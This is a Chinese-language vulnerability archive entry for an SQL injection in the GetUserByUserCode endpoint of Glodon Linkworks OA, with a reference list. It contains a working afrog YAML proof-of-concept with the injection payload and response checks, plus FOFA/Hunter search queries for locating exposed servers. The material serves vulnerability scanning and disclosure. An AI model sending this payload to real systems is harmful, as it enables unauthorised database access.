---
title: 'glodon-linkworks-Getuserbyusercode-sqli: 广联达oa Linkworks Getuserbyusercode 存在SQL注入'
cve: ''
severity: 高危
type: ''
vendor: 广联达
product: 广联达oa Linkworks
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/glodon-linkworks-Getuserbyusercode-sqli.yaml
biupoc_url: https://poc.biu.life/ti/QKuS2yBqs6eIbONowUBVmJZE2gzgspcuCvqBzXr-F2GGbB8wUD4zlnbJxnqk1s-sMoEfB_t5cnQ8m62bBO1f5sgKHDnUC60YtSdZaP-yEXV-KimXEi6FDSbxdCfKo3s5P70n
references:
- https://github.com/Sec-Fork/POC-20240918/blob/main/%E5%B9%BF%E8%81%94%E8%BE%BE
- https://stack.chaitin.com/poc/detail/4292
- https://github.com/OracleNep/GlodonScan
- https://www.cnvd.org.cn/flaw/show/CNVD-2020-58350
- https://blog.csdn.net/qq_36618918/article/details/135915705
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://cn-sec.com/archives/tag/linkworks
- http://www.nic.bjchyedu.cn/xxaq/aqtg/202408/t20240819_104208.html
- https://github.com/OracleNep/GlodonScan/blob/main/EXP.md
---

# glodon-linkworks-Getuserbyusercode-sqli: 广联达oa Linkworks Getuserbyusercode 存在SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QKuS2yBqs6eIbONowUBVmJZE2gzgspcuCvqBzXr-F2GGbB8wUD4zlnbJxnqk1s-sMoEfB_t5cnQ8m62bBO1f5sgKHDnUC60YtSdZaP-yEXV-KimXEi6FDSbxdCfKo3s5P70n) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：广联达oa Linkworks
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

广联达 Linkworks办公OA Getuserbyusercode 存在sql注入fofa: body="/Services/Identification/"hunter: web.body="/Services/Identification/"

## PoC

```yaml
id: glodon-linkworks-Getuserbyusercode-sqli

info:
  name: 广联达oa Linkworks Getuserbyusercode 存在SQL注入
  author: hufei,Y3y1ng
  severity: high
  verified: true
  description: |
    广联达 Linkworks办公OA Getuserbyusercode 存在sql注入
    fofa: body="/Services/Identification/"
    hunter: web.body="/Services/Identification/"
  reference:
    - https://github.com/iamHuFei/HVVault/blob/main/docs/%E5%B9%BF%E8%81%94%E8%BE%BE/glodon-linkworks-getuserbyusercode-sqli.yaml
  tags: glodon,linkworks,sqli,oa
  created: 2023/09/18

rules:
  r0: #验证SQL注入
    request:
      method: GET
      path: /Org/service/Service.asmx/GetUserByUserCode?userCode=1%27-1/user--%27&EncryptData=1
    expression: >
      response.status == 500 && 
      response.body.bcontains(b"nvarchar") &&
      response.body.bcontains(b"39")
expression: r0()
```

独立文件：[`pocs/2025/2025_glodon-linkworks-getuserbyusercode-sqli-广联达oa-linkworks-getuserbyusercode-存在sql注入.yaml`](../../pocs/2025/2025_glodon-linkworks-getuserbyusercode-sqli-广联达oa-linkworks-getuserbyusercode-存在sql注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/glodon-linkworks-Getuserbyusercode-sqli.yaml
- https://github.com/Sec-Fork/POC-20240918/blob/main/%E5%B9%BF%E8%81%94%E8%BE%BE
- https://stack.chaitin.com/poc/detail/4292
- https://github.com/OracleNep/GlodonScan
- https://www.cnvd.org.cn/flaw/show/CNVD-2020-58350
- https://blog.csdn.net/qq_36618918/article/details/135915705
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://cn-sec.com/archives/tag/linkworks
- http://www.nic.bjchyedu.cn/xxaq/aqtg/202408/t20240819_104208.html
- https://github.com/OracleNep/GlodonScan/blob/main/EXP.md
